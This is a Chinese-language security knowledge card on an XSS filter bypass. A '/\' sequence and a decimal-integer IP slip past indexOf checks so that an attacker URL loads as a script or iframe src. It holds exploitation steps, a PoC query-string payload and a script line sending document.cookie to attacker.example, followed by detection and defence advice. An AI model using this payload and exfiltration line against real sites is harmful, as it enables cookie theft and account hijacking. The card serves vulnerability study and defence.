---
id: web-generic-xss-backslash-decimal-ip-filter-bypass-script-src-injection
title: 前端 indexOf 黑名单防外链绕过：`/\` 反斜杠顶替 `//` + 十进制整数 IP 规避 `.` 检查，经 message 驱动把 URL 写入 script/iframe src 实现同源脚本注入
type: scenario
domain: web
path: web/generic/xss
technique: backslash-decimal-ip-url-blacklist-bypass-script-src-injection
tags:
- xss
- url-parser
- parser-differential
- blacklist-bypass
- backslash
- postmessage
- script-src
- cookie-theft
- frontend
- cve-less
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:13:57+08:00'
  notes: 已对照原文第二道 Web 题文字、构造 URL 与图 04 源码核对：window.onload 把 location.search 的 JSON decodeURIComponent 后 postMessage 给自身；message 处理器对 e.data.iframe.value 做 indexOf('.')/indexOf('//')/indexOf('. ') 三连黑名单，type=iframe 走 lce 建 iframe，否则 lls 建 script src；原文用 JSON 的 u002f/u005c 编码表达斜杠+反斜杠与十进制整数 IP 1998326715:8889/a 绕过并在 VPS 放页面打 cookie，均与卡片一致；卡内以占位符代替目标；原文未给组件版本；dedup 除自身外 top 候选（redirect indexof 0.9026、url-whitelist decode-userinfo 0.8939、unescape-urlencoded script-src 0.887 等）机制不同，dedup_review 成立；未本地复现。
url: /docs/web/generic/xss/web-generic-xss-backslash-decimal-ip-filter-bypass-script-src-injection/
draft: false
kb_aliases:
- 反斜杠绕过 indexOf('//')
- 十进制整数 IP 绕过点号检查
- /\ 协议相对 URL 绕过
- postMessage iframe value 注入
- script src 黑名单绕过
- URL 解析差异前端黑名单绕过
---

## 一句话结论

页面把 `location.search` 的 JSON 解码后 `postMessage` 给自身，`message` 处理器对 `iframe.value` 只做 `indexOf('.') == -1 && indexOf('//') == -1 && indexOf('. ') == -1` 的黑名单校验就把它用作 `<script src>` 或 iframe `src`。攻击者用 `/\`（斜杠+反斜杠）顶替 `//`、用十进制整数形式 IP（如 `1998326715`，不含点号）顶替域名，`/\1998326715:8889/a` 既不含 `//` 也不含 `.`，却会被浏览器归一化成 `//1998326715:8889/a` 的协议相对 URL 去加载攻击者脚本——脚本在页面源内执行，可窃取 cookie。

## 原理

- **页面逻辑**（原题关键代码）：`window.onload` 执行 `postMessage(JSON.parse(decodeURIComponent(location.search.substr(1))), '*')`，把 query string 里 URL 编码的 JSON 发给自身；`window.addEventListener('message', ...)` 取 `e.data.iframe.value`，校验通过后分派：`e.data.iframe.type == "iframe"` 时用 `lce(doc, ['iframe','width','0','height','0','src', value], parent)` 建 iframe；否则调用 `lls(value)`（创建 `<script src=value>` 挂到文档）。
- **黑名单的意图与漏洞**：三个 `indexOf` 检查想挡住「带点号的域名」和「`//` 协议相对/带协议 URL」两类外链写法；但它们是字符串黑名单，不是 URL 解析。
  - `/\`：字符串里是「斜杠 + 反斜杠」，不含 `//` 子串，通过 `indexOf("//") == -1`。
  - 整数 IP：`1998326715` 这类十进制（`inet_aton` 的 32 位整数形式）主机名没有 `.`，通过 `indexOf('.') == -1`。
- **浏览器 URL 归一化**：WHATWG URL 解析器对 http/https 等 special scheme 把反斜杠 `\` 当作 `/`；相对地址 `/\<host>` 因此被当作 network-path reference `//<host>` 解析，主机为整数 IP、端口 8889，浏览器向攻击者服务器发请求。
- **sink 危害**：`lls()` 生成的 `<script src>` 是经典跨域脚本包含——脚本内容来自攻击者服务器，但执行上下文是页面所在源，可直接读 `document.cookie`、以受害者身份调用接口；`type == "iframe"` 分支则把攻击者页面嵌进 iframe。原文用「在 VPS 上放页面打 cookie」的方式验证了脚本注入。
- **JSON 编码细节**：payload 通过 URL 编码的 JSON 传递，`/`、`\` 可写成 JSON 的 `/`、`\` 转义，避免 URL 编码歧义。

## 触发条件

- 前端把用户可控的 JSON/字符串（query、postMessage 等）用作 `<script src>` / iframe `src`，且只用 `indexOf` 之类字符串黑名单过滤 `//`、`.`。
- 消息处理器可从外部触发（本场景页面自己把 `location.search` postMessage 给自身，攻击者只需构造 URL）。
- 目标为 http/https 页面，浏览器按 WHATWG 规则把 `\` 归一化为 `/`。

## 利用步骤

1. 读前端 JS：找 `message` 监听器里的过滤条件与 sink（`lls` → `<script src>`，`lce(..., 'src', value)` → iframe 或 script）。
2. 把攻击者服务器地址转成十进制整数 IP（如 `IP → inet_aton` 的 host 序整数，免点号），并在其 root 或指定路径托管恶意脚本（窃取 cookie / 以受害者身份请求）。
3. 构造 URL：`/\<整数IP>:<端口>/<路径>`（不含 `.`、不含 `//`）；写入 JSON：`{"iframe":{"value":"/\<整数IP>:8889/a"}}`。
4. URL 编码 JSON 后放查询串并让受害者/机器人访问：`?{%22iframe%22:{%22value%22:%20%22/\<整数IP>:8889/a%22}}`。
5. 页面 onload 解码并 postMessage，处理器校验通过后 `lls()` 加载该 URL → 浏览器请求 `http://<整数IP>:8889/a`，恶意脚本在目标源执行，回传 `document.cookie`。
6. 若需 iframe 形式，JSON 里加 `"type":"iframe"` 走 `lce` 分支嵌入攻击者页面。

## PoC

```text
# 目标页面 URL（JSON 的 / 和 \ 用 /、\ 表示；1998326715 为十进制整数 IP）
http://target/?{%22iframe%22:{%22value%22:%20%22/\1998326715:8889/a%22}}

# value 解码：/\1998326715:8889/a
# 过滤检查：indexOf('.')==-1 且 indexOf('//')==-1 均通过
# 浏览器解析：http://1998326715:8889/a  （位于目标页面源内执行的 script）
```

```js
// 攻击者服务器 /a 返回的脚本（在目标源执行）
document.location = '//attacker.example/collect?c=' + encodeURIComponent(document.cookie);
```

## 变体与关联

- 同类 URL 解析差异：[[web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak]]（正则提取 authority vs 浏览器在 `\` 处终止 authority，绕 endsWith 域白名单后 postMessage 泄露）——本卡是「JS 字符串黑名单 + script/iframe src」，那条是「域白名单正则 + postMessage 目标域」，机制与 sink 不同。
- 其他整数/省略点号的 IP 写法（`0x` 十六进制、八进制、省略段 `127.1`）在只查 `.` 的过滤下同理可用。
- 边界：若服务端/前端改用 `new URL()` 解析并做协议与 host 白名单（或 CSP `script-src 'self'`），本绕过失效。

## 检测与防御

- 不要把字符串黑名单当 URL 校验：用 `new URL(value, location.href)` 解析后按协议（仅 http/https）与 host 白名单判断。
- 禁止把不可信输入作为 `<script src>`/iframe `src`；确需加载外部资源时限定可信源并加 SRI。
- 部署 CSP `script-src` 白名单；cookie 加 HttpOnly，降低脚本注入后的凭证窃取面。
- 检测：请求查询串中出现 `\`、`%5c`、`/\`、十进制整数 IP；前端出现 `postMessage(JSON.parse(decodeURIComponent(location.search...` 一类危险模式。
